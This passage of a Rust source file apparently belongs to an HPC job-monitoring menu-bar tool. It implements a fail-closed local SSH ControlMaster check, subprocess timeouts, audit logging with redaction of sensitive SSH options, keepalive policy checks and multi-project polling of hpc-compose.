//! Fail-closed 0-packet 2FA fetch guard, keepalive policy enforcement,
//! `audit.jsonl` command logger, and `hpc-compose --format json` poller.
//!
//! Prior-art attribution (MIT License): adapts the local `ssh -O check` +
//! `ProxyCommand=/usr/bin/false` guard pattern from SlurmHUD and command audit
//! log + explicit keepalive cap pattern from SlurmBar.

use std::collections::{BTreeMap, BTreeSet};
use std::fs;
use std::io::{Read, Write};
use std::path::{Component, Path, PathBuf};
use std::process::{Command, ExitStatus, Stdio};
use std::sync::mpsc;
use std::time::{Duration, Instant, SystemTime, UNIX_EPOCH};

use anyhow::{Context, Result, bail};
use serde::{Deserialize, Serialize};
use serde_json::Value as JsonValue;

use crate::config::{BarConfig, KeepalivePolicy, ProjectsRegistry, TrackedProject};
use crate::launcher::resolved_fix_command;
use crate::sanitize::{
    middle_ellipsis, sanitize_remote_text, validate_job_id, validate_remote_host,
    validate_safe_ident,
};
use crate::snapshot::{
    AlertTransition, BarSnapshot, ClusterSessionSnapshot, Freshness, GPU_UTIL_HISTORY_MAX,
    JobCardSnapshot, PATTERN_FINDINGS_MAX, PatternFindingBrief, PostMortemEventRow,
    PostMortemSnapshot, ProjectPollState, ProjectStatusSnapshot, SNAPSHOT_SCHEMA_VERSION,
    SeenState, ServiceBrief, SessionTransition, StateLock, TELEMETRY_STALE_AFTER_SECONDS,
    TelemetryBrief, VisualAttention, bound_snapshot_jobs, detect_session_transitions_with_history,
    detect_transitions_with_known_terminals, discard_snapshot_set_aside_for_demo,
    ensure_private_dir, format_exit_status, job_actions, load_seen_state, map_wire_attention,
    map_wire_freshness, open_private_append, read_previous_real_snapshot, reduce_fleet,
    reduce_monitoring_state, retain_banner_alerts, retain_session_transitions, retain_transitions,
    save_seen_state, summarize_arrays, write_private_atomic, write_snapshot_atomic,
};

/// [`project_match`] ranks: the job's Compose file is the project's.
pub const PROJECT_MATCH_FILE: u8 = 3;
/// The job's Compose file is in the directory of the project's.
pub const PROJECT_MATCH_DIRECTORY: u8 = 2;
/// The job's Compose file is elsewhere under the project root.
pub const PROJECT_MATCH_ROOT: u8 = 1;
/// The entry carries no paths to compare.
pub const PROJECT_MATCH_UNVERIFIED: u8 = 0;

pub const FAIL_CLOSED_MUX_SSH_OPTS: &str = "-o BatchMode=yes -o ControlMaster=no -o ProxyCommand=false -o ConnectTimeout=5 -o ServerAliveInterval=5 -o ServerAliveCountMax=2";

const SSH_MUX_CHECK_TIMEOUT: Duration = Duration::from_secs(5);
const HPC_COMPOSE_POLL_TIMEOUT: Duration = Duration::from_secs(30);
/// Overall wall-clock budget for one multi-project poll, strictly below the
/// macOS app's 45 s subprocess kill timeout so slow projects never starve
/// healthy ones or get `poll` killed mid-run.
const OVERALL_POLL_BUDGET: Duration = Duration::from_secs(35);
const PIPE_DRAIN_GRACE: Duration = Duration::from_millis(200);
const AUDIT_MAX_ENTRIES: usize = 2_000;
const AUDIT_KEEP_ENTRIES: usize = 1_500;
const AUDIT_ROTATE_CHECK_BYTES: u64 = 128 * 1024;

#[cfg(unix)]
unsafe extern "C" {
    fn kill(pid: std::ffi::c_int, sig: std::ffi::c_int) -> std::ffi::c_int;
}

#[cfg(unix)]
const SIGKILL: std::ffi::c_int = 9;

#[cfg(unix)]
fn kill_process_group(pgid: Option<std::ffi::c_int>) {
    if let Some(pgid) = pgid {
        // SAFETY: `child` was placed in its own process group (`process_group(0)`)
        // with `pgid > 0`. Either `child` has not been reaped yet or a descendant
        // in its process group still holds a pipe open, keeping `pgid` pinned.
        unsafe {
            kill(-pgid, SIGKILL);
        }
    }
}

fn spawn_pipe_reader<R: Read + Send + 'static>(mut pipe: R) -> mpsc::Receiver<Vec<u8>> {
    let (tx, rx) = mpsc::channel();
    std::thread::spawn(move || {
        let mut buf = Vec::new();
        let _ = pipe.read_to_end(&mut buf);
        let _ = tx.send(buf);
    });
    rx
}

pub(crate) struct TimedOutput {
    pub status: Option<ExitStatus>,
    pub stdout: Vec<u8>,
    pub stderr: Vec<u8>,
    pub timed_out: bool,
}

/// Spawns `cmd` in its own Unix process group, optionally writes `stdin_payload`,
/// drains stdout/stderr on background threads so full pipe buffers never
/// deadlock, bounds all pipe reader joins to `timeout`, and kills + reaps the
/// child (and its process group, including any pipe-holding grandchild) if
/// `timeout` elapses.
pub(crate) fn run_command_with_timeout(
    mut cmd: Command,
    stdin_payload: Option<&[u8]>,
    capture_output: bool,
    timeout: Duration,
) -> std::io::Result<TimedOutput> {
    if stdin_payload.is_some() {
        cmd.stdin(Stdio::piped());
    } else {
        cmd.stdin(Stdio::null());
    }
    if capture_output {
        cmd.stdout(Stdio::piped()).stderr(Stdio::piped());
    } else {
        cmd.stdout(Stdio::null()).stderr(Stdio::null());
    }
    #[cfg(unix)]
    {
        use std::os::unix::process::CommandExt;
        cmd.process_group(0);
    }

    let mut child = cmd.spawn()?;
    #[cfg(unix)]
    let pgid = std::ffi::c_int::try_from(child.id())
        .ok()
        .filter(|&p| p > 0);

    let stdin_rx = if let (Some(bytes), Some(mut stdin)) = (stdin_payload, child.stdin.take()) {
        let data = bytes.to_vec();
        let (tx, rx) = mpsc::channel();
        std::thread::spawn(move || {
            let _ = stdin.write_all(&data);
            drop(stdin);
            let _ = tx.send(());
        });
        Some(rx)
    } else {
        None
    };

    let stdout_rx = child.stdout.take().map(spawn_pipe_reader);
    let stderr_rx = child.stderr.take().map(spawn_pipe_reader);

    let deadline = Instant::now() + timeout;
    let mut status = None;
    let mut timed_out = false;
    let mut poll_ms = 2u64;
    loop {
        match child.try_wait()? {
            Some(s) => {
                status = Some(s);
                break;
            }
            None => {
                let now = Instant::now();
                if now >= deadline {
                    timed_out = true;
                    #[cfg(unix)]
                    kill_process_group(pgid);
                    let _ = child.kill();
                    let _ = child.wait();
                    break;
                }
                let remaining = deadline.saturating_duration_since(now);
                std::thread::sleep(remaining.min(Duration::from_millis(poll_ms)));
                poll_ms = (poll_ms * 2).min(20);
            }
        }
    }

    if let Some(rx) = stdin_rx {
        let wait = if timed_out {
            PIPE_DRAIN_GRACE
        } else {
            deadline
                .saturating_duration_since(Instant::now())
                .max(PIPE_DRAIN_GRACE)
        };
        let _ = rx.recv_timeout(wait);
    }

    let mut drain = |rx: Option<mpsc::Receiver<Vec<u8>>>| -> Vec<u8> {
        let Some(rx) = rx else {
            return Vec::new();
        };
        let wait = if timed_out {
            PIPE_DRAIN_GRACE
        } else {
            deadline.saturating_duration_since(Instant::now())
        };
        match rx.recv_timeout(wait) {
            Ok(bytes) => bytes,
            Err(_) => {
                if !timed_out {
                    timed_out = true;
                    #[cfg(unix)]
                    kill_process_group(pgid);
                }
                rx.recv_timeout(PIPE_DRAIN_GRACE).unwrap_or_default()
            }
        }
    };
    let stdout = drain(stdout_rx);
    let stderr = drain(stderr_rx);

    Ok(TimedOutput {
        status,
        stdout,
        stderr,
        timed_out,
    })
}

/// Splits a shell-style option string into argument tokens using POSIX
/// single-quote, double-quote, and backslash-escape rules.
pub fn split_shell_words(input: &str) -> Result<Vec<String>, String> {
    let mut words = Vec::new();
    let mut current = String::new();
    let mut in_word = false;
    let mut chars = input.chars().peekable();

    while let Some(ch) = chars.next() {
        match ch {
            c if c.is_whitespace() => {
                if in_word {
                    words.push(std::mem::take(&mut current));
                    in_word = false;
                }
            }
            '\'' => {
                in_word = true;
                let mut closed = false;
                for next in chars.by_ref() {
                    if next == '\'' {
                        closed = true;
                        break;
                    }
                    current.push(next);
                }
                if !closed {
                    return Err("unclosed single quote".to_string());
                }
            }
            '"' => {
                in_word = true;
                let mut closed = false;
                while let Some(next) = chars.next() {
                    match next {
                        '"' => {
                            closed = true;
                            break;
                        }
                        '\\' => match chars.next() {
                            Some(escaped @ ('"' | '\\' | '$' | '`' | '\n')) => {
                                if escaped != '\n' {
                                    current.push(escaped);
                                }
                            }
                            Some(other) => {
                                current.push('\\');
                                current.push(other);
                            }
                            None => return Err("unclosed double quote".to_string()),
                        },
                        other => current.push(other),
                    }
                }
                if !closed {
                    return Err("unclosed double quote".to_string());
                }
            }
            '\\' => {
                in_word = true;
                match chars.next() {
                    Some('\n') => {}
                    Some(escaped) => current.push(escaped),
                    None => return Err("trailing backslash escape".to_string()),
                }
            }
            other => {
                in_word = true;
                current.push(other);
            }
        }
    }
    if in_word {
        words.push(current);
    }
    Ok(words)
}

fn specifies_control_path(opts: &[String]) -> bool {
    let mut iter = opts.iter();
    while let Some(arg) = iter.next() {
        if arg == "-S" || (arg.starts_with("-S") && arg.len() > 2) {
            return true;
        }
        let pair = if arg == "-o" {
            iter.next().map(String::as_str)
        } else {
            arg.strip_prefix("-o")
        };
        if let Some(pair) = pair
            && let Some((k, _)) = pair.split_once('=').or_else(|| pair.split_once(' '))
            && k.trim().eq_ignore_ascii_case("ControlPath")
        {
            return true;
        }
    }
    false
}

fn is_sensitive_ssh_option(key: &str) -> bool {
    [
        "IdentityFile",
        "CertificateFile",
        "ProxyCommand",
        "LocalCommand",
        "RemoteCommand",
        "SetEnv",
        "IdentityAgent",
        "PKCS11Provider",
        "UserKnownHostsFile",
    ]
    .iter()
    .any(|sensitive| key.trim().eq_ignore_ascii_case(sensitive))
}

fn redact_ssh_option_pair(pair: &str) -> String {
    if let Some((k, _)) = pair.split_once('=')
        && is_sensitive_ssh_option(k)
    {
        return format!("{k}=<redacted>");
    }
    if let Some((k, _)) = pair.split_once(' ')
        && is_sensitive_ssh_option(k)
    {
        return format!("{k} <redacted>");
    }
    pair.to_string()
}

/// Redacts sensitive SSH option values (identity files, proxy/local/remote
/// commands, `SetEnv`, agents) before persisting argv to `audit.jsonl`.
#[must_use]
pub fn redact_ssh_argv(argv: &[String]) -> Vec<String> {
    let mut out = Vec::with_capacity(argv.len());
    let mut iter = argv.iter();
    while let Some(arg) = iter.next() {
        if arg == "-i" {
            out.push(arg.clone());
            if iter.next().is_some() {
                out.push("<redacted>".to_string());
            }
        } else if arg.starts_with("-i") && arg.len() > 2 {
            out.push("-i<redacted>".to_string());
        } else if arg == "-o" {
            out.push(arg.clone());
            if let Some(pair) = iter.next() {
                out.push(redact_ssh_option_pair(pair));
            }
        } else if let Some(pair) = arg.strip_prefix("-o") {
            out.push(format!("-o{}", redact_ssh_option_pair(pair)));
        } else {
            out.push(arg.clone());
        }
    }
    out
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct AuditLogEntry {
    pub ts_unix: u64,
    pub program: String,
    pub argv: Vec<String>,
    pub exit_code: Option<i32>,
    pub duration_ms: u64,
    pub note: Option<String>,
}

fn now_unix() -> u64 {
    SystemTime::now()
        .duration_since(UNIX_EPOCH)
        .map(|d| d.as_secs())
        .unwrap_or(0)
}

fn rotate_audit_log_if_needed(state_dir: &Path, path: &Path) {
    let Ok(meta) = fs::metadata(path) else {
        return;
    };
    if meta.len() < AUDIT_ROTATE_CHECK_BYTES {
        return;
    }
    let Ok(raw) = fs::read_to_string(path) else {
        return;
    };
    let lines: Vec<&str> = raw.lines().collect();
    if lines.len() <= AUDIT_MAX_ENTRIES {
        return;
    }
    let start = lines.len().saturating_sub(AUDIT_KEEP_ENTRIES);
    let mut trimmed = lines[start..].join("\n");
    trimmed.push('\n');
    let _ = write_private_atomic(state_dir, "audit.jsonl", trimmed.as_bytes());
}

fn append_audit_entry(state_dir: &Path, entry: &AuditLogEntry) {
    if ensure_private_dir(state_dir).is_err() {
        return;
    }
    let path = state_dir.join("audit.jsonl");
    if let Ok(mut f) = open_private_append(&path)
        && let Ok(line) = serde_json::to_string(entry)
    {
        let _ = writeln!(f, "{line}");
        drop(f);
        rotate_audit_log_if_needed(state_dir, &path);
    }
}

/// Checks locally whether an OpenSSH ControlMaster socket is live (`ssh -O check`)
/// with **zero network packets**. Returns `true` iff the master is alive.
pub fn check_ssh_mux_local(
    ssh_bin: &str,
    host: &str,
    extra_ssh_opts: Option<&str>,
    state_dir: &Path,
) -> bool {
    check_ssh_mux_local_with_timeout(
        ssh_bin,
        host,
        extra_ssh_opts,
        state_dir,
        SSH_MUX_CHECK_TIMEOUT,
    )
}

fn check_ssh_mux_local_with_timeout(
    ssh_bin: &str,
    host: &str,
    extra_ssh_opts: Option<&str>,
    state_dir: &Path,
    timeout: Duration,
) -> bool {
    check_ssh_mux_local_with_extra_args(ssh_bin, host, &[], extra_ssh_opts, state_dir, timeout)
}

fn check_ssh_mux_local_with_extra_args(
    ssh_bin: &str,
    host: &str,
    settings_ssh_opts: &[String],
    extra_ssh_opts: Option<&str>,
    state_dir: &Path,
    timeout: Duration,
) -> bool {
    // OpenSSH uses first-match-wins: place fail-closed options BEFORE any user options.
    let mut args = vec![
        "-o".to_string(),
        "BatchMode=yes".to_string(),
        "-o".to_string(),
        "ControlMaster=no".to_string(),
    ];
    let mut user_opts = Vec::new();
    if let Some(opts) = extra_ssh_opts
        && !opts.trim().is_empty()
    {
        match split_shell_words(opts) {
            Ok(parsed) => user_opts = parsed,
            Err(err) => {
                append_audit_entry(
                    state_dir,
                    &AuditLogEntry {
                        ts_unix: now_unix(),
                        program: ssh_bin.to_string(),
                        argv: redact_ssh_argv(&args),
                        exit_code: None,
                        duration_ms: 0,
                        note: Some(format!("mux_invalid_ssh_opts: {err}")),
                    },
                );
                return false;
            }
        }
    }
    user_opts.extend(settings_ssh_opts.iter().cloned());
    let has_control_path = specifies_control_path(&user_opts);
    args.extend(user_opts);
    // Fallback ControlPath goes AFTER user options so explicit user ControlPath/-S wins.
    if !has_control_path {
        args.push("-o".to_string());
        args.push("ControlPath=~/.ssh/cm-%r@%h:%p".to_string());
    }
    args.push("-O".to_string());
    args.push("check".to_string());
    args.push("--".to_string());
    args.push(host.to_string());

    let t0 = Instant::now();
    let mut cmd = Command::new(ssh_bin);
    cmd.args(&args);
    let result = run_command_with_timeout(cmd, None, false, timeout);
    let (ok, exit_code, note) = match result {
        Ok(out) if out.timed_out => (false, None, "mux_timeout_killed"),
        Ok(out) => {
            let live = out.status.is_some_and(|s| s.success());
            (
                live,
                out.status.and_then(|s| s.code()),
                if live {
                    "mux_live"
                } else {
                    "mux_absent_0_packets"
                },
            )
        }
        Err(_) => (false, None, "mux_spawn_failed"),
    };
    append_audit_entry(
        state_dir,
        &AuditLogEntry {
            ts_unix: now_unix(),
            program: ssh_bin.to_string(),
            argv: redact_ssh_argv(&args),
            exit_code,
            duration_ms: t0.elapsed().as_millis() as u64,
            note: Some(note.to_string()),
        },
    );
    ok
}

/// Discovers `.hpc-compose/settings.toml` by checking `HPC_COMPOSE_SETTINGS_FILE`
/// or walking upward from `project_root`, matching `hpc-compose` resolution.
fn discover_project_settings_path(project_root: &Path) -> Option<PathBuf> {
    if let Ok(explicit) = std::env::var("HPC_COMPOSE_SETTINGS_FILE") {
        let trimmed = explicit.trim();
        if !trimmed.is_empty() {
            let path = PathBuf::from(trimmed);
            if path.is_file() {
                return Some(path);
            }
        }
    }
    for dir in project_root.ancestors() {
        let candidate = dir.join(".hpc-compose").join("settings.toml");
        if candidate.is_file() {
            return Some(candidate);
        }
    }
    None
}

/// Reads `[profiles.<profile>].ssh_opts` (falling back to `[defaults].ssh_opts`)
/// from a discovered `.hpc-compose/settings.toml` for the local `ssh -O check`
/// fallback when `hpc-compose remote status` is unavailable.
fn read_settings_ssh_opts(settings_path: &Path, profile: Option<&str>) -> Vec<String> {
    let Ok(raw) = fs::read_to_string(settings_path) else {
        return Vec::new();
    };
    let Ok(table) = toml::from_str::<toml::Table>(&raw) else {
        return Vec::new();
    };
    let parse_opts = |section: &toml::Table| -> Vec<String> {
        section
            .get("ssh_opts")
            .and_then(toml::Value::as_array)
            .map(|arr| {
                arr.iter()
                    .filter_map(toml::Value::as_str)
                    .map(str::to_string)
                    .collect()
            })
            .unwrap_or_default()
    };
    if let Some(profile_name) = profile
        && let Some(prof_table) = table
            .get("profiles")
            .and_then(toml::Value::as_table)
            .and_then(|profiles| profiles.get(profile_name))
            .and_then(toml::Value::as_table)
    {
        let opts = parse_opts(prof_table);
        if !opts.is_empty() {
            return opts;
        }
    }
    table
        .get("defaults")
        .and_then(toml::Value::as_table)
        .map(parse_opts)
        .unwrap_or_default()
}

/// Delegates the zero-packet local ControlMaster check to `hpc-compose remote
/// status --format json` when the project has `.hpc-compose/settings.toml`,
/// honoring profile/settings `ssh_opts` (such as `ControlPath=~/.ssh/cm-%C`).
/// Returns `None` if the binary does not support `remote status` or returned a
/// non-matching payload so callers fall back cleanly to local `ssh -O check`.
fn check_ssh_mux_via_remote_status(
    hpc_compose_bin: &str,
    project_root: &Path,
    profile: Option<&str>,
    host: &str,
    extra_ssh_opts: Option<&str>,
    state_dir: &Path,
    timeout: Duration,
) -> Option<bool> {
    if !project_root.is_dir() {
        return None;
    }
    let mut args = vec![
        "remote".to_string(),
        "status".to_string(),
        format!("--remote={host}"),
        "--format".to_string(),
        "json".to_string(),
    ];
    if let Some(prof) = profile {
        args.push("--profile".to_string());
        args.push(prof.to_string());
    }
    let fail_closed = build_fail_closed_ssh_opts(extra_ssh_opts);
    let t0 = Instant::now();
    let mut cmd = Command::new(hpc_compose_bin);
    cmd.current_dir(project_root)
        .args(&args)
        .env("HPC_COMPOSE_REMOTE_MUX_ONLY", "1")
        .env("HPC_COMPOSE_REMOTE_SSH_OPTS", &fail_closed);
    let result = run_command_with_timeout(cmd, None, true, timeout);
    let (parsed, exit_code, note) = match result {
        Ok(out) if out.timed_out => (Some(false), None, "remote_status_mux_timeout_killed"),
        Ok(out) if out.status.is_some_and(|s| s.success()) => {
            let status_bool = serde_json::from_slice::<JsonValue>(&out.stdout)
                .ok()
                .filter(|v| v.get("schema_version").and_then(JsonValue::as_u64) == Some(1))
                .and_then(|v| {
                    v.get("sessions")
                        .and_then(JsonValue::as_array)
                        .and_then(|arr| arr.first())
                        .and_then(|row| row.get("authenticated"))
                        .and_then(JsonValue::as_bool)
                });
            let note = match status_bool {
                Some(true) => "remote_status_mux_live",
                Some(false) => "remote_status_mux_absent_0_packets",
                None => "remote_status_unsupported_fallback",
            };
            (status_bool, out.status.and_then(|s| s.code()), note)
        }
        Ok(out) => (
            None,
            out.status.and_then(|s| s.code()),
            "remote_status_fallback",
        ),
        Err(_) => (None, None, "remote_status_spawn_fallback"),
    };
    append_audit_entry(
        state_dir,
        &AuditLogEntry {
            ts_unix: now_unix(),
            program: hpc_compose_bin.to_string(),
            argv: args,
            exit_code,
            duration_ms: t0.elapsed().as_millis() as u64,
            note: Some(note.to_string()),
        },
    );
    parsed
}

/// Builds the fail-closed `HPC_COMPOSE_REMOTE_SSH_OPTS` string, prepending
/// `BatchMode=yes ControlMaster=no ProxyCommand=false ConnectTimeout=5
/// ServerAliveInterval=5 ServerAliveCountMax=2` BEFORE any user-configured SSH
/// options so OpenSSH's first-match-wins rule always enforces fail-closed mode.
#[must_use]
pub fn build_fail_closed_ssh_opts(existing: Option<&str>) -> String {
    match existing.map(str::trim).filter(|s| !s.is_empty()) {
        Some(base) => format!("{FAIL_CLOSED_MUX_SSH_OPTS} {base}"),
        None => FAIL_CLOSED_MUX_SSH_OPTS.to_string(),
    }
}

/// Evaluates whether the configured [`KeepalivePolicy`] permits an automatic
/// remote poll for `profile` at `now`.
#[must_use]
pub fn keepalive_allows_poll(
    policy: &KeepalivePolicy,
    manual_trigger: bool,
    has_active_job: bool,
    session_first_seen_unix: Option<u64>,
    now: u64,
) -> (bool, Option<u64>, &'static str) {
    if manual_trigger {
        return (true, None, "manual");
    }
    match policy {
        KeepalivePolicy::Manual => (false, None, "manual_only"),
        KeepalivePolicy::WhileJobsActive => (has_active_job, None, "while_jobs_active"),
        KeepalivePolicy::CapHours { cap_hours } => {
            let start = session_first_seen_unix.unwrap_or(now);
            let cap_deadline = start.saturating_add(cap_hours.saturating_mul(3600));
            (now < cap_deadline, Some(cap_deadline), "keepalive_cap")
        }
    }
}

/// Result of one poll: the persisted snapshot plus the job and session
/// transitions first detected by this poll (carried-forward earlier ones are
/// excluded).
#[derive(Debug, Clone)]
pub struct PollOutcome {
    pub snapshot: BarSnapshot,
    pub new_transitions: Vec<AlertTransition>,
    pub new_session_transitions: Vec<SessionTransition>,
}

/// Local ControlMaster check results of one poll, keyed by
/// `(ssh_bin, settings_path, profile, remote_host)`, so projects sharing a
/// cluster and settings do not re-check while projects with distinct settings
/// `ControlPath` configurations never collide.
type MuxChecks = BTreeMap<(String, Option<PathBuf>, Option<String>, String), bool>;

/// How one tracked project was handled during a poll.
enum ProjectPoll {
    /// `hpc-compose jobs list` ran and its jobs were parsed.
    Polled,
    /// No remote command ran (SSH master absent, or the keepalive policy
    /// paused polling); previously known jobs are carried forward marked with
    /// `freshness` instead of vanishing.
    Skipped {
        freshness: Freshness,
        state: ProjectPollState,
        note: String,
    },
}

/// Checks the parts of a `projects.toml` entry that end up on a command line.
fn validate_project(project: &TrackedProject) -> Result<()> {
    if let Some(profile) = project.profile.as_deref() {
        validate_safe_ident("profile", profile)?;
    }
    if let Some(remote_host) = project.remote.as_deref() {
        validate_remote_host(remote_host)?;
    }
    Ok(())
}

/// Messages of the errors [`run_hpc_compose_json_with_timeout`] and
/// [`parse_jobs_list_payload`] raise when `hpc-compose` answered, but with
/// output this version cannot read.
const UNREADABLE_OUTPUT_ERRORS: [&str; 3] = [
    "failed to parse hpc-compose JSON output",
    "unsupported hpc-compose schema_version",
    "invalid jobs list response",
];

const MISCONFIGURED_POLL_ERRORS: [&str; 1] = ["project folder not found:"];

/// Misconfigured project root (see [`MISCONFIGURED_POLL_ERRORS`]), unreadable
/// output (see [`UNREADABLE_OUTPUT_ERRORS`]), or an unreachable `hpc-compose`.
fn classify_poll_failure(err: &anyhow::Error) -> ProjectPollState {
    let misconfigured = err.chain().any(|cause| {
        let text = cause.to_string();
        MISCONFIGURED_POLL_ERRORS
            .iter()
            .any(|prefix| text.starts_with(prefix))
    });
    if misconfigured {
        return ProjectPollState::Misconfigured;
    }
    let unreadable = err.chain().any(|cause| {
        let text = cause.to_string();
        UNREADABLE_OUTPUT_ERRORS
            .iter()
            .any(|prefix| text.starts_with(prefix))
    });
    if unreadable {
        ProjectPollState::Unreadable
    } else {
        ProjectPollState::Unreachable
    }
}

/// Whether `job`, a card of an earlier snapshot, was produced by `project`.
/// Cards written before they carried `project_compose_file` match on root,
/// profile, and remote host.
fn card_belongs_to(job: &JobCardSnapshot, project: &TrackedProject) -> bool {
    if job.project_key() == project.identity_key() {
        return true;
    }
    job.project_compose_file.is_none()
        && Path::new(&job.project_root) == project.project_root
        && job.profile == project.profile
        && job.remote == project.remote
}

/// Polls all registered projects strictly through the fail-closed fetch guard,
/// compares the result with the previous `snapshot.json` to find alert
/// transitions, writes the new snapshot atomically under an exclusive
/// `StateLock`, and returns both.
pub fn poll_all_projects(
    config: &BarConfig,
    registry: &ProjectsRegistry,
    state_dir: &Path,
    manual_trigger: bool,
) -> Result<PollOutcome> {
    let lock = StateLock::acquire(state_dir)?;
    poll_all_projects_with_lock(config, registry, state_dir, manual_trigger, &lock)
}

/// Same as [`poll_all_projects`], reusing an already-held [`StateLock`] so a
/// caller (such as `hpc-compose-bar poll`) can hold the lock continuously
/// across both polling and alert recording.
///
/// Projects are told apart by identity (root, Compose file, profile, remote
/// host), never by alias: a project that cannot be polled carries forward
/// only the cards it produced itself, and the cards of all projects are
/// merged into one per job (see [`deduplicate_job_cards`]) before anything
/// is counted, compared, or written.
pub fn poll_all_projects_with_lock(
    config: &BarConfig,
    registry: &ProjectsRegistry,
    state_dir: &Path,
    manual_trigger: bool,
    lock: &StateLock,
) -> Result<PollOutcome> {
    poll_all_projects_with_lock_and_budget(
        config,
        registry,
        state_dir,
        manual_trigger,
        lock,
        OVERALL_POLL_BUDGET,
        HPC_COMPOSE_POLL_TIMEOUT,
    )
}

#[allow(clippy::too_many_arguments)]
fn poll_all_projects_with_lock_and_budget(
    config: &BarConfig,
    registry: &ProjectsRegistry,
    state_dir: &Path,
    manual_trigger: bool,
    _lock: &StateLock,
    overall_budget: Duration,
    per_project_timeout: Duration,
) -> Result<PollOutcome> {
    let poll_deadline = Instant::now() + overall_budget;
    let now = now_unix();
    // Compare against real monitoring state, never against `poll --demo`.
    let previous = read_previous_real_snapshot(state_dir);
    let mut seen = load_seen_state(state_dir);
    seen.prune_expired_snoozes(now);
    let wake_jump = seen.last_poll_unix.is_some_and(|prev| {
        now.saturating_sub(prev) > config.poll_interval_seconds.saturating_mul(4).max(120)
    });
    let duplicate_aliases = registry.duplicate_aliases();
    // State written before projects had identity keys lists aliases; such an
    // entry still counts for a project whose alias is unique.
    let mut baselined: BTreeSet<String> = registry
        .projects
        .iter()
        .filter(|p| {
            seen.baselined_projects.contains(&p.identity_key())
                || (!duplicate_aliases.contains(&p.alias)
                    && seen.baselined_projects.contains(&p.alias))
        })
        .map(TrackedProject::identity_key)
        .collect();

    let mut jobs = Vec::new();
    let mut sessions = Vec::new();
    let mut mux_checks = MuxChecks::new();
    let mut polled_projects = BTreeSet::new();
    let mut project_statuses = Vec::with_capacity(registry.projects.len());
    let existing_ssh_opts = std::env::var("HPC_COMPOSE_REMOTE_SSH_OPTS").ok();
    let min_slice = (overall_budget / 7).min(Duration::from_secs(5));

    for (idx, project) in registry.projects.iter().enumerate() {
        let identity = project.identity_key();
        let mut status = ProjectStatusSnapshot {
            alias: project.alias.clone(),
            project_root: project.project_root.display().to_string(),
            compose_file: project.configured_compose_file().map(str::to_string),
            profile: project.profile.clone(),
            remote: project.remote.clone(),
            state: ProjectPollState::Live,
            last_success_unix: previous
                .as_ref()
                .and_then(|p| p.projects.iter().find(|s| s.identity_key() == identity))
                .and_then(|s| s.last_success_unix),
            automatic_polling: false,
            duplicate_alias: duplicate_aliases.contains(&project.alias),
            note: None,
        };
        let remaining = poll_deadline.saturating_duration_since(Instant::now());
        if remaining.is_zero() {
            let note = format!(
                "overall poll budget ({}s) exhausted; carried forward",
                overall_budget.as_secs().max(1)
            );
            let has_prev_jobs = previous
                .as_ref()
                .is_some_and(|p| p.jobs.iter().any(|j| card_belongs_to(j, project)));
            let carried_freshness = if has_prev_jobs {
                Freshness::Stale
            } else {
                Freshness::Offline
            };
            if let Some(remote_host) = project.remote.as_deref() {
                push_session_row(
                    &mut sessions,
                    ClusterSessionSnapshot {
                        profile: project
                            .profile
                            .clone()
                            .unwrap_or_else(|| remote_host.to_string()),
                        settings_profile: project.profile.clone(),
                        login_host: remote_host.to_string(),
                        freshness: carried_freshness,
                        deadline_unix: None,
                        deadline_basis: None,
                        notify_email_configured: project.notify_email_configured,
                        note: Some(note.clone()),
                        project_root: Some(project.project_root.display().to_string()),
                        deadline_is_estimate: false,
                    },
                );
            }
            carry_forward_jobs(
                previous.as_ref(),
                project,
                carried_freshness,
                &seen,
                now,
                &mut jobs,
            );
            status.state = ProjectPollState::Unreachable;
            status.note = Some(note);
            project_statuses.push(status);
            continue;
        }
        let remaining_projects = registry.projects.len().saturating_sub(idx);
        let fair_share = if remaining_projects > 1 {
            (remaining / remaining_projects as u32).max(min_slice.min(remaining))
        } else {
            remaining
        };
        let project_timeout = fair_share.min(per_project_timeout).min(remaining);
        let outcome = validate_project(project)
            .map_err(|err| (ProjectPollState::Misconfigured, err))
            .and_then(|()| {
                poll_one_project(
                    config,
                    project,
                    previous.as_ref(),
                    &baselined,
                    state_dir,
                    existing_ssh_opts.as_deref(),
                    manual_trigger,
                    now,
                    project_timeout,
                    &mut seen,
                    &mut mux_checks,
                    &mut jobs,
                    &mut sessions,
                )
                .map_err(|err| (classify_poll_failure(&err), err))
            });
        match outcome {
            Ok(ProjectPoll::Polled) => {
                status.last_success_unix = Some(now);
                polled_projects.insert(identity);
            }
            Ok(ProjectPoll::Skipped {
                freshness,
                state,
                note,
            }) => {
                status.state = state;
                status.note = Some(note);
                carry_forward_jobs(previous.as_ref(), project, freshness, &seen, now, &mut jobs);
            }
            Err((state, err)) => {
                let clean_note =
                    middle_ellipsis(&sanitize_remote_text(&format!("{err:#}")), 160, false);
                eprintln!(
                    "hpc-compose-bar: poll failed for project '{}': {clean_note}",
                    sanitize_remote_text(&project.alias)
                );
                let has_prev_jobs = previous
                    .as_ref()
                    .is_some_and(|p| p.jobs.iter().any(|j| card_belongs_to(j, project)));
                let carried_freshness = if has_prev_jobs {
                    Freshness::Stale
                } else {
                    Freshness::Offline
                };
                if state != ProjectPollState::Misconfigured
                    && let Some(remote_host) = project.remote.as_deref()
                {
                    push_session_row(
                        &mut sessions,
                        ClusterSessionSnapshot {
                            profile: project
                                .profile
                                .clone()
                                .unwrap_or_else(|| remote_host.to_string()),
                            settings_profile: project.profile.clone(),
                            login_host: remote_host.to_string(),
                            freshness: carried_freshness,
                            deadline_unix: None,
                            deadline_basis: None,
                            notify_email_configured: project.notify_email_configured,
                            note: Some(clean_note.clone()),
                            project_root: Some(project.project_root.display().to_string()),
                            deadline_is_estimate: false,
                        },
                    );
                }
                carry_forward_jobs(
                    previous.as_ref(),
                    project,
                    carried_freshness,
                    &seen,
                    now,
                    &mut jobs,
                );
                status.state = state;
                status.note = Some(clean_note);
            }
        }
        project_statuses.push(status);
    }

    // Preserve `finished_at_unix` across polls (and stamp `now` when a previously
    // active job is first observed terminal) so bounded terminal ranking/aging
    // reflects real finish/submission age instead of the latest poll time.
    if let Some(prev) = previous.as_ref() {
        for job in &mut jobs {
            if job.terminal
                && job.finished_at_unix.is_none()
                && let Some(prev_job) = prev.jobs.iter().find(|p| p.card_key() == job.card_key())
            {
                if let Some(ts) = prev_job.finished_at_unix {
                    job.finished_at_unix = Some(ts);
                } else if !prev_job.terminal {
                    job.finished_at_unix = Some(now);
                }
            }
        }
    }

    // An acknowledgment is for the attempt that ended. A job observed
    // running again (requeued or restarted) is a new attempt whose outcome
    // nobody has seen yet.
    for job in jobs
        .iter_mut()
